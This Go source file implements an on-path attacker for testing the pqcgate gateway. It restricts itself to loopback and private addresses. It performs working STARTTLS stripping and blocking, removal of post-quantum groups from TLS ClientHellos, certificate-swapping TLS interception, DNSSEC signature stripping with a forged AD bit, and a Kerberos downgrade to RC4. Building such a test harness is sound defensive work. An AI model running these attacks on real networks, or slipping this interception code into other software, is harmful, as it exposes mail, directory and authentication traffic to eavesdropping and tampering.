// Package adversary is an on-path attacker for testing pqcgate. It sits
// between a client and a server and performs the downgrade attacks the
// gateway is meant to defeat. It refuses to listen on or connect to
// anything but loopback, private (RFC 1918 / RFC 4193) and link-local
// addresses, so it can only be pointed at a local test network.
package adversary

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/miekg/dns"

	"github.com/silvieon/pqcgate/internal/krb"
)

// Attacks per protocol.
var Attacks = map[string][]string{
	"smtp":     {"none", "strip", "block", "downgrade", "intercept"},
	"imap":     {"none", "strip", "block", "downgrade"},
	"pop3":     {"none", "strip", "block", "downgrade"},
	"xmpp":     {"none", "strip", "block", "downgrade"},
	"ldap":     {"none", "block", "downgrade"},
	"tls":      {"none", "downgrade", "intercept"},
	"dns":      {"none", "rrsig-strip", "ad-forge"},
	"kerberos": {"none", "etype-downgrade"},
}

type Config struct {
	Listen, Target, Proto, Attack string
	// Cert is presented to clients by the intercept attack.
	Cert *tls.Certificate
	// StripAlgorithms: DNSSEC algorithms removed by rrsig-strip (default: 253, 254).
	StripAlgorithms []uint8
	Log             io.Writer
}

// CheckLocal refuses public addresses.
func CheckLocal(addr string) error {
	host, _, err := net.SplitHostPort(addr)
	if err != nil {
		return err
	}
	ips, err := net.LookupIP(host)
	if host == "" {
		return nil // wildcard listen on this host
	}
	if err != nil {
		return err
	}
	for _, ip := range ips {
		if !(ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() || ip.IsUnspecified()) {
			return fmt.Errorf("adversary: %s resolves to %s, which is not a loopback/private/link-local address; refusing", host, ip)
		}
	}
	return nil
}

func (c *Config) logf(f string, a ...any) {
	if c.Log != nil {
		fmt.Fprintf(c.Log, "%s adversary[%s/%s] %s\n", time.Now().UTC().Format(time.RFC3339), c.Proto, c.Attack, fmt.Sprintf(f, a...))
	}
}

// Run serves until ctx is done.
func Run(ctx context.Context, c *Config) error {
	ok := false
	for _, a := range Attacks[c.Proto] {
		if a == c.Attack {
			ok = true
		}
	}
	if !ok {
		return fmt.Errorf("attack %q not available for %q (have %v)", c.Attack, c.Proto, Attacks[c.Proto])
	}
	if err := CheckLocal(c.Listen); err != nil {
		return err
	}
	if err := CheckLocal(c.Target); err != nil {
		return err
	}
	if c.Attack == "intercept" && c.Cert == nil {
		return errors.New("intercept needs a certificate")
	}
	if len(c.StripAlgorithms) == 0 {
		c.StripAlgorithms = []uint8{253, 254}
	}
	ln, err := net.Listen("tcp", c.Listen)
	if err != nil {
		return err
	}
	var pc net.PacketConn
	if c.Proto == "dns" || c.Proto == "kerberos" {
		if pc, err = net.ListenPacket("udp", ln.Addr().String()); err != nil {
			return err
		}
		go c.udpLoop(pc)
	}
	go func() {
		<-ctx.Done()
		ln.Close()
		if pc != nil {
			pc.Close()
		}
	}()
	c.logf("listening on %s, target %s", ln.Addr(), c.Target)
	for {
		cl, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			continue
		}
		go c.handle(cl)
	}
}

func (c *Config) handle(cl net.Conn) {
	defer cl.Close()
	sv, err := net.DialTimeout("tcp", c.Target, 10*time.Second)
	if err != nil {
		c.logf("dial target: %v", err)
		return
	}
	defer sv.Close()
	c.logf("connection from %s", cl.RemoteAddr())
	switch {
	case c.Attack == "none":
		pipe(cl, sv, nil, nil)
	case c.Proto == "dns":
		c.streamMsgs(cl, sv, 2)
	case c.Proto == "kerberos":
		c.streamMsgs(cl, sv, 4)
	case c.Attack == "strip":
		c.strip(cl, sv)
	case c.Attack == "block":
		c.block(cl, sv)
	case c.Attack == "downgrade":
		c.downgrade(cl, sv)
	case c.Attack == "intercept":
		c.intercept(cl, sv)
	}
}

func pipe(a, b net.Conn, ar, br io.Reader) {
	if ar == nil {
		ar = a
	}
	if br == nil {
		br = b
	}
	var wg sync.WaitGroup
	wg.Add(2)
	go func() { defer wg.Done(); io.Copy(b, ar); b.Close() }()
	go func() { defer wg.Done(); io.Copy(a, br); a.Close() }()
	wg.Wait()
}

// ---------- STARTTLS stripping: hide the capability from the client ----------

var reXMPPStartTLS = regexp.MustCompile(`(?s)<starttls[^>]*?(/>|>.*?</starttls>)`)

func (c *Config) strip(cl, sv net.Conn) {
	if c.Proto == "ldap" { // LDAP advertises nothing in-band; stripping = refusing the extended op
		c.block(cl, sv)
		return
	}
	go func() { io.Copy(sv, cl); sv.Close() }()
	if c.Proto == "xmpp" {
		buf := make([]byte, 32*1024)
		for i := 0; ; i++ {
			n, err := sv.Read(buf)
			if n > 0 {
				out := buf[:n]
				if i < 8 && reXMPPStartTLS.Match(out) {
					out = reXMPPStartTLS.ReplaceAll(out, nil)
					c.logf("removed <starttls/> from stream features")
				}
				cl.Write(out)
			}
			if err != nil {
				cl.Close()
				return
			}
		}
	}
	r := bufio.NewReader(sv)
	var pending []string // SMTP multi-line reply
	for n := 0; ; n++ {
		line, err := r.ReadString('\n')
		if err != nil {
			if line != "" {
				cl.Write([]byte(line))
			}
			cl.Close()
			return
		}
		if n > 40 {
			cl.Write([]byte(line))
			continue
		}
		t := strings.TrimRight(line, "\r\n")
		switch c.Proto {
		case "smtp":
			pending = append(pending, t)
			if len(t) >= 4 && t[3] == '-' {
				continue
			}
			var keep []string
			for _, l := range pending {
				if len(l) > 4 && strings.EqualFold(strings.TrimSpace(l[4:]), "STARTTLS") {
					c.logf("removed %q from EHLO reply", l)
					continue
				}
				keep = append(keep, l)
			}
			for i, l := range keep {
				if len(l) >= 4 {
					sep := "-"
					if i == len(keep)-1 {
						sep = " "
					}
					l = l[:3] + sep + l[4:]
				}
				cl.Write([]byte(l + "\r\n"))
			}
			pending = nil
		case "imap":
			if strings.Contains(strings.ToUpper(t), "CAPABILITY") {
				nt := regexp.MustCompile(`(?i) (STARTTLS|LOGINDISABLED)\b`).ReplaceAllString(t, "")
				if nt != t {
					c.logf("removed STARTTLS/LOGINDISABLED from %q", t)
				}
				t = nt
			}
			cl.Write([]byte(t + "\r\n"))
		case "pop3":
			if strings.EqualFold(t, "STLS") {
				c.logf("removed STLS from CAPA")
				continue
			}
			cl.Write([]byte(t + "\r\n"))
		}
	}
}

// ---------- STARTTLS blocking: answer the upgrade with an error ----------

const oidStartTLS = "1.3.6.1.4.1.1466.20037"

func (c *Config) block(cl, sv net.Conn) {
	go func() { io.Copy(cl, sv); cl.Close() }()
	r := bufio.NewReader(cl)
	if c.Proto == "ldap" {
		for {
			msg, err := readBER(r)
			if err != nil {
				sv.Close()
				return
			}
			if id, ok := ldapStartTLS(msg); ok {
				c.logf("answered LDAP StartTLS with unavailable(52)")
				cl.Write(ldapExtResp(id, 52, "StartTLS unavailable"))
				continue
			}
			sv.Write(msg)
		}
	}
	if c.Proto == "xmpp" {
		var acc []byte
		buf := make([]byte, 16*1024)
		for {
			n, err := r.Read(buf)
			if n > 0 {
				acc = append(acc, buf[:n]...)
				if i := bytes.Index(acc, []byte("<starttls")); i >= 0 {
					sv.Write(acc[:i])
					c.logf("answered <starttls/> with <failure/>")
					cl.Write([]byte("<failure xmlns='urn:ietf:params:xml:ns:xmpp-tls'/></stream:stream>"))
					cl.Close()
					sv.Close()
					return
				}
				sv.Write(acc)
				acc = acc[:0]
			}
			if err != nil {
				sv.Close()
				return
			}
		}
	}
	for {
		line, err := r.ReadString('\n')
		if err != nil {
			sv.Close()
			return
		}
		t := strings.TrimRight(line, "\r\n")
		f := strings.Fields(t)
		switch {
		case c.Proto == "smtp" && strings.EqualFold(t, "STARTTLS"):
			c.logf("answered STARTTLS with 454")
			cl.Write([]byte("454 4.7.0 TLS not available due to temporary reason\r\n"))
		case c.Proto == "imap" && len(f) == 2 && strings.EqualFold(f[1], "STARTTLS"):
			c.logf("answered STARTTLS with BAD")
			cl.Write([]byte(f[0] + " BAD STARTTLS not available\r\n"))
		case c.Proto == "pop3" && strings.EqualFold(t, "STLS"):
			c.logf("answered STLS with -ERR")
			cl.Write([]byte("-ERR STLS not available\r\n"))
		default:
			sv.Write([]byte(line))
		}
	}
}

// ---------- ClientHello downgrade: remove PQC groups and key shares ----------

func (c *Config) downgrade(cl, sv net.Conn) {
	go func() { io.Copy(cl, sv); cl.Close() }()
	r := bufio.NewReaderSize(cl, 64*1024)
	for {
		if c.Proto == "ldap" {
			b, err := r.Peek(1)
			if err != nil {
				sv.Close()
				return
			}
			if b[0] != 0x16 {
				msg, err := readBER(r)
				if err != nil {
					sv.Close()
					return
				}
				sv.Write(msg)
				continue
			}
		}
		b, err := r.Peek(1)
		if err != nil {
			sv.Close()
			return
		}
		if b[0] == 0x16 { // TLS handshake record: the ClientHello
			hdr := make([]byte, 5)
			if _, err := io.ReadFull(r, hdr); err != nil {
				return
			}
			body := make([]byte, binary.BigEndian.Uint16(hdr[3:5]))
			if _, err := io.ReadFull(r, body); err != nil {
				return
			}
			rec := append(hdr, body...)
			out, removed, err := RewriteClientHello(rec)
			if err != nil {
				c.logf("ClientHello rewrite failed: %v", err)
				out = rec
			} else {
				c.logf("removed groups %v from ClientHello supported_groups and key_share", removed)
			}
			sv.Write(out)
			io.Copy(sv, r)
			sv.Close()
			return
		}
		// Plaintext before STARTTLS: forward byte by byte up to the next
		// possible record start (text protocols never contain 0x16).
		n := r.Buffered()
		if n == 0 {
			n = 1
		}
		chunk, _ := r.Peek(n)
		if i := bytes.IndexByte(chunk, 0x16); i > 0 {
			chunk = chunk[:i]
		}
		sv.Write(chunk)
		r.Discard(len(chunk))
	}
}

// pqcGroups are removed by the downgrade attack.
var pqcGroups = map[uint16]bool{0x11EC: true, 0x11EB: true, 0x11ED: true, 0x0200: true, 0x0201: true, 0x0202: true, 0x6399: true}

// RewriteClientHello removes PQC hybrid groups from supported_groups and
// key_share in a TLS record holding a ClientHello.
func RewriteClientHello(rec []byte) ([]byte, []uint16, error) {
	if len(rec) < 9 || rec[0] != 0x16 || rec[5] != 0x01 {
		return nil, nil, errors.New("not a ClientHello record")
	}
	hs := rec[5:]
	hlen := int(hs[1])<<16 | int(hs[2])<<8 | int(hs[3])
	if 4+hlen > len(hs) {
		return nil, nil, errors.New("ClientHello split across records")
	}
	ch := hs[4 : 4+hlen]
	p := 2 + 32
	if p >= len(ch) {
		return nil, nil, errors.New("short")
	}
	p += 1 + int(ch[p]) // session id
	p += 2 + int(binary.BigEndian.Uint16(ch[p:]))
	p += 1 + int(ch[p]) // compression
	if p+2 > len(ch) {
		return nil, nil, errors.New("no extensions")
	}
	head := ch[:p]
	exts := ch[p+2:]
	var removed []uint16
	var nexts []byte
	for len(exts) >= 4 {
		typ := binary.BigEndian.Uint16(exts)
		l := int(binary.BigEndian.Uint16(exts[2:]))
		if 4+l > len(exts) {
			return nil, nil, errors.New("bad extension")
		}
		data := exts[4 : 4+l]
		switch typ {
		case 10: // supported_groups
			var g []byte
			for i := 2; i+1 < len(data); i += 2 {
				id := binary.BigEndian.Uint16(data[i:])
				if pqcGroups[id] {
					removed = append(removed, id)
					continue
				}
				g = append(g, data[i], data[i+1])
			}
			data = append(u16(len(g)), g...)
		case 51: // key_share
			var ks []byte
			d := data[2:]
			for len(d) >= 4 {
				id := binary.BigEndian.Uint16(d)
				kl := int(binary.BigEndian.Uint16(d[2:]))
				if 4+kl > len(d) {
					break
				}
				if !pqcGroups[id] {
					ks = append(ks, d[:4+kl]...)
				}
				d = d[4+kl:]
			}
			data = append(u16(len(ks)), ks...)
		}
		nexts = append(nexts, u16(int(typ))...)
		nexts = append(nexts, u16(len(data))...)
		nexts = append(nexts, data...)
		exts = exts[4+l:]
	}
	nch := append(append(append([]byte{}, head...), u16(len(nexts))...), nexts...)
	nhs := append([]byte{0x01, byte(len(nch) >> 16), byte(len(nch) >> 8), byte(len(nch))}, nch...)
	nhs = append(nhs, hs[4+hlen:]...)
	out := append([]byte{rec[0], rec[1], rec[2]}, u16(len(nhs))...)
	return append(out, nhs...), removed, nil
}

func u16(n int) []byte { return []byte{byte(n >> 8), byte(n)} }

// ---------- TLS interception: terminate and re-originate ----------

// intercept is an active man-in-the-middle with its own certificate. It
// negotiates PQC on both sides, so a PQC check alone cannot see it: only a
// client that verifies the server certificate (DANE, MTA-STS, PKIX) can.
func (c *Config) intercept(cl, sv net.Conn) {
	scfg := &tls.Config{Certificates: []tls.Certificate{*c.Cert}}
	ccfg := &tls.Config{InsecureSkipVerify: true}
	if c.Proto == "tls" {
		tc := tls.Server(cl, scfg)
		if tc.Handshake() != nil {
			return
		}
		ts := tls.Client(sv, ccfg)
		if ts.Handshake() != nil {
			return
		}
		c.logf("intercepting: client side %#04x, server side %#04x", tc.ConnectionState().CurveID, ts.ConnectionState().CurveID)
		pipe(tc, ts, nil, nil)
		return
	}
	// SMTP: relay until the client asks for STARTTLS, then run TLS on both legs.
	cr, sr := bufio.NewReader(cl), bufio.NewReader(sv)
	relayReply := func() (string, error) {
		var last string
		for {
			l, err := sr.ReadString('\n')
			if err != nil {
				return "", err
			}
			cl.Write([]byte(l))
			last = l
			if len(l) < 4 || l[3] != '-' {
				return last, nil
			}
		}
	}
	if _, err := relayReply(); err != nil {
		return
	}
	for {
		line, err := cr.ReadString('\n')
		if err != nil {
			return
		}
		if strings.EqualFold(strings.TrimSpace(line), "STARTTLS") {
			sv.Write([]byte("STARTTLS\r\n"))
			l, err := sr.ReadString('\n')
			if err != nil || !strings.HasPrefix(l, "220") {
				return
			}
			cl.Write([]byte("220 2.0.0 Ready to start TLS\r\n"))
			tc := tls.Server(cl, scfg)
			if tc.Handshake() != nil {
				c.logf("client rejected the interception certificate")
				return
			}
			ts := tls.Client(sv, ccfg)
			if ts.Handshake() != nil {
				return
			}
			c.logf("intercepting SMTP: client side %#04x, server side %#04x", tc.ConnectionState().CurveID, ts.ConnectionState().CurveID)
			pipe(tc, ts, nil, nil)
			return
		}
		sv.Write([]byte(line))
		if _, err := relayReply(); err != nil {
			return
		}
	}
}

// ---------- DNS and Kerberos message rewriting ----------

func (c *Config) udpLoop(pc net.PacketConn) {
	buf := make([]byte, 65535)
	for {
		n, addr, err := pc.ReadFrom(buf)
		if err != nil {
			return
		}
		pkt := append([]byte(nil), buf[:n]...)
		go func() {
			up, err := net.DialTimeout("udp", c.Target, 5*time.Second)
			if err != nil {
				return
			}
			defer up.Close()
			up.SetDeadline(time.Now().Add(10 * time.Second))
			up.Write(c.rewriteRequest(pkt))
			rb := make([]byte, 65535)
			m, err := up.Read(rb)
			if err != nil {
				return
			}
			pc.WriteTo(c.rewriteResponse(rb[:m]), addr)
		}()
	}
}

// streamMsgs relays length-prefixed messages over TCP (DNS: 2 bytes, Kerberos: 4).
func (c *Config) streamMsgs(cl, sv net.Conn, prefix int) {
	read := func(r io.Reader) ([]byte, error) {
		h := make([]byte, prefix)
		if _, err := io.ReadFull(r, h); err != nil {
			return nil, err
		}
		var n int
		for _, b := range h {
			n = n<<8 | int(b)
		}
		m := make([]byte, n)
		_, err := io.ReadFull(r, m)
		return m, err
	}
	write := func(w io.Writer, m []byte) {
		h := make([]byte, prefix)
		n := len(m)
		for i := prefix - 1; i >= 0; i-- {
			h[i] = byte(n)
			n >>= 8
		}
		w.Write(append(h, m...))
	}
	for {
		q, err := read(cl)
		if err != nil {
			return
		}
		write(sv, c.rewriteRequest(q))
		a, err := read(sv)
		if err != nil {
			return
		}
		write(cl, c.rewriteResponse(a))
	}
}

func (c *Config) rewriteRequest(pkt []byte) []byte {
	if c.Proto == "kerberos" && c.Attack == "etype-downgrade" {
		if r, err := krb.ParseRequest(pkt); err == nil {
			out, err := krb.RewriteETypes(pkt, []int32{23})
			if err == nil {
				c.logf("rewrote %s etypes %s -> rc4-hmac", r.Realm, krb.ETypeList(r.ETypes))
				return out
			}
		}
	}
	return pkt
}

func (c *Config) rewriteResponse(pkt []byte) []byte {
	if c.Proto != "dns" || c.Attack == "none" {
		return pkt
	}
	m := new(dns.Msg)
	if m.Unpack(pkt) != nil {
		return pkt
	}
	strip := map[uint8]bool{}
	for _, a := range c.StripAlgorithms {
		strip[a] = true
	}
	n := 0
	filter := func(rrs []dns.RR) []dns.RR {
		var out []dns.RR
		for _, rr := range rrs {
			if sig, ok := rr.(*dns.RRSIG); ok && (c.Attack == "ad-forge" || strip[sig.Algorithm]) {
				n++
				continue
			}
			out = append(out, rr)
		}
		return out
	}
	m.Answer, m.Ns = filter(m.Answer), filter(m.Ns)
	if c.Attack == "ad-forge" {
		m.AuthenticatedData = true
	}
	c.logf("%s: removed %d RRSIGs from answer for %s (AD=%v)", c.Attack, n, qname(m), m.AuthenticatedData)
	out, err := m.Pack()
	if err != nil {
		return pkt
	}
	return out
}

func qname(m *dns.Msg) string {
	if len(m.Question) > 0 {
		return m.Question[0].Name
	}
	return "?"
}

// ---------- small LDAP helpers ----------

func readBER(r *bufio.Reader) ([]byte, error) {
	h, err := r.Peek(2)
	if err != nil {
		return nil, err
	}
	n := int(h[1])
	hl := 2
	if h[1]&0x80 != 0 {
		k := int(h[1] & 0x7f)
		hh, err := r.Peek(2 + k)
		if err != nil {
			return nil, err
		}
		n = 0
		for _, b := range hh[2:] {
			n = n<<8 | int(b)
		}
		hl = 2 + k
	}
	m := make([]byte, hl+n)
	_, err = io.ReadFull(r, m)
	return m, err
}

func ldapStartTLS(msg []byte) ([]byte, bool) {
	t, err := krb.Parse(msg)
	if err != nil || len(t) != 1 {
		return nil, false
	}
	p, err := krb.Parse(t[0].Content)
	if err != nil || len(p) < 2 || p[1].Class != 1 || p[1].Tag != 23 {
		return nil, false
	}
	e, err := krb.Parse(p[1].Content)
	if err != nil || len(e) < 1 {
		return nil, false
	}
	return p[0].Content, string(e[0].Content) == oidStartTLS
}

func ldapExtResp(id []byte, code byte, diag string) []byte {
	op := append(krb.Enc(0, false, 10, []byte{code}), krb.Enc(0, false, 4, nil)...)
	op = append(op, krb.Enc(0, false, 4, []byte(diag))...)
	op = append(op, krb.Enc(2, false, 10, []byte(oidStartTLS))...)
	body := append(krb.Enc(0, false, 2, id), krb.Enc(1, true, 24, op)...)
	return krb.Enc(0, true, 16, body)
}
